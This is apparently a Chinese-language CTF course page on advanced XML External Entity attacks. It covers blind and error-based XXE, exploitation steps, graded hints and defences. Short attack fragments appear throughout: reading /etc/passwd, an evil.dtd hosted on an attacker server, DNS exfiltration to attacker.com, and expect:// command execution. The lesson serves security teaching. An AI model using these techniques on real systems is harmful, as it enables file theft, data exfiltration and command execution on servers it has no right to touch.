---
layout: page
title: W213：XXE深入
---

# W213：XXE深入


## 為什麼重要

XML 外部實體（XML External Entity, XXE）漏洞讓應用程式在解析含惡意 DTD 的 XML 時，存取本機檔案、執行內網掃描甚至遠端程式碼執行。CTF 進階 XXE 題目常結合盲目 XXE、錯誤回應外帶（Error-Based XXE）、FTP/文件協議與 PHP Expect 模組，要求參賽者理解 DTD 結構、實體參數與回應解析，才能從無回應的盲目注入轉換為資料外洩。


## 核心概念

- **XXE (XML External Entity)**：XML 解析器處理外部實體定義時，攻擊者可指向本機檔案或內網資源，導致資訊外洩與服務探勘。
- **DTD 與實體**：`<!ENTITY name SYSTEM "file:///etc/passwd">` 定義外部實體，解析時會將檔案內容替換進文件。
- **參數實體 (Parameter Entity)**：`<!ENTITY % name SYSTEM "...">` 僅在 DTD 內使用，常用於盲目 XXE 與錯誤回應外帶。
- **錯誤回應 XXE**：惡意 DTD 導致解析器錯誤，錯誤訊息中夾帶本機檔案內容，適合無直接回應但回傳錯誤頁面的場景。
- **盲目 XXE**：伺服器發出外部請求但不回傳內容，需搭配外部 DNS/HTTP 伺服器確認請求觸發，或透過錯誤外帶取回資料。
- **協議擴充**：`file://` 讀取本機檔案、`http://`/`ftp://` 存取內網服務、`expect://` 執行系統指令（PHP）。
- **防禦方式**：停用外部實體與 DTD 處理、使用安全解析器設定、採用 JSON 取代 XML、嚴格驗證輸入結構。


## 實作步驟

1. 找出接受 XML 輸入的端點，例如 SOAP API、匯入功能、設定檔上傳、RSS 解析。
2. 傳送包含外部實體的 XML，嘗試讀取 `file:///etc/passwd`，觀察回應是否包含檔案內容。
3. 若無直接回應，改用參數實體與外部 DTD，構造錯誤回應 XXE，讓錯誤訊息夾帶敏感檔案內容。
4. 對盲目 XXE，將 DTD 放在可控伺服器，XML 透過 `http://your-server.com/evil.dtd` 載入，並在 DTD 內發出請求至你的 DNS/HTTP 伺服器。
5. 使用外部伺服器紀錄 DNS/HTTP 請求，確認伺服器發出網路請求，驗證盲目 XXE 成立。
6. 嘗試內網掃描，將 SYSTEM URI 指向 `http://127.0.0.1:port`，根據回應或錯誤差異判斷開放埠。
7. 若支援 `expect://` 協議（PHP），嘗試 `expect://id` 或 `expect://cat /flag` 直接執行系統指令。
8. 嘗試將讀取到的檔案內容編碼後置於子網域或查詢參數，透過外部 DNS/HTTP 伺服器外洩資料。
9. 分析不同 XML 解析器（libxml2、Xerces、System.Xml）的行為差異，選擇適當 payload。
10. 撰寫完整 XXE 利用腳本，在受控環境驗證檔案讀取、錯誤外帶與盲目外洩的完整流程。


## 作業清單

- [ ] 找出接受 XML 輸入的端點與內容類型。
- [ ] 傳送外部實體 XML 嘗試讀取 `file:///etc/passwd`。
- [ ] 觀察回應差異，判斷直接 XXE 是否成立。
- [ ] 構造參數實體與錯誤回應 XXE  payload。
- [ ] 部署外部 DTD 伺服器，驗證盲目 XXE 請求觸發。
- [ ] 使用外部 DNS/HTTP 伺服器紀錄並確認盲目請求。
- [ ] 嘗試 `http://` 與 `ftp://` 協議掃描內網埠。
- [ ] 若環境支援，嘗試 `expect://` 執行系統指令。
- [ ] 將敏感資料編碼後透過 DNS/HTTP 外洩。
- [ ] 撰寫防禦建議，包括停用外部實體、DTD 與安全解析器設定。


## 分級提示與摺疊答案


### 初級：XXE 漏洞的成因是什麼？

<details>
<summary>提示：XML 解析器處理 DTD 中定義的外部實體時，未限制實體所指向的資源，導致伺服器讀取本機或內網檔案。</summary>

攻擊者在 XML 中定義 `SYSTEM "file:///etc/passwd"` 等外部實體，解析器會讀取指定資源並將內容插入文件，若應用回傳解析結果，敏感檔案內容即外洩。
</details>


### 中級：無直接回應時如何利用盲目 XXE 外洩資料？

<details>
<summary>提示：使用外部 DTD 與參數實體，將敏感資料置於錯誤訊息，或讓伺服器向你的 DNS/HTTP 伺服器發出包含資料的請求。</summary>

盲目 XXE 可透過外部 DTD 發出 DNS 查詢，例如 `http://<資料>.attacker.com`，你在 DNS 紀錄收到請求即得資料；或搭配錯誤外帶，讓解析器錯誤訊息夾帶檔案內容回傳。
</details>


### 進階：如何根據不同 XML 解析器選擇 payload？

<details>
<summary>提示：libxml2、Xerces、System.Xml 對外部實體、參數實體與 expect 協議的支援不同，需先識別解析器再選 payload。</summary>

PHP libxml2 預設可能停用外部實體，Java Xerces 常支援 DTD 與參數實體，.NET System.Xml 預設禁止 DTD 但可透過設定開啟；先透過錯誤訊息或版本標頭識別解析器，再對應選擇實體類型與協議。
</details>


---

> ⚠️ 注意：所有實作僅限於你擁有權限或授權的環境，嚴禁未經授權攻擊第三方系統。本課不提供挑戰題目的 flag 或密碼。


## 延伸閱讀與工具

- OWASP XXE 處理與防禦說明：停用外部實體與 DTD。
- PortSwigger Web Security Academy：XXE 與盲目 XXE 實驗。
- XML External Entity (XXE) Processing – CWE-611。
- Burp Suite：擷取與修改 XML 請求，測試各類 XXE payload。
- 已知解析器行為差異：libxml2、Xerces、System.Xml、lxml。


## 總結

本課介紹了 XXE 的核心概念、DTD 與參數實體、錯誤回應外帶、盲目 XXE 與協議攻擊，請完成作業清單並驗證防禦措施，再進入下一課。
